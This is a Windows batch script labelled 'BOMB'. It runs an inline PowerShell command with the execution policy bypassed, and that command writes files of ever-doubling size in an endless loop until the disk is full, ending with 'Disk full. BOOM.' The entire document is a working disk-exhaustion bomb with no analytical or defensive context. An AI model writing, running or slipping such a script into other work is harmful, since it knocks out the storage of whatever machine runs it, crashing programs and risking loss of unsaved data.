@echo off
title BOMB
setlocal enabledelayedexpansion
echo Growing bomb: 1 KB, 2 KB, 4 KB, ... until the disk is full. Ctrl+C to abort.

powershell -NoProfile -ExecutionPolicy Bypass -Command ^
"$chunk = New-Object byte[] (1024*1024); $size = 1024; $n = 0; while ($true) { $path = 'bomb_' + $n + '.dat'; $fs = [IO.File]::Open($path, 'CreateNew'); try { while ($fs.Length -lt $size) { $fs.Write($chunk, 0, [Math]::Min($chunk.Length, $size - $fs.Length)) } } finally { $fs.Close() }; $n++; $size *= 2 }"

echo Disk full. BOOM.
pause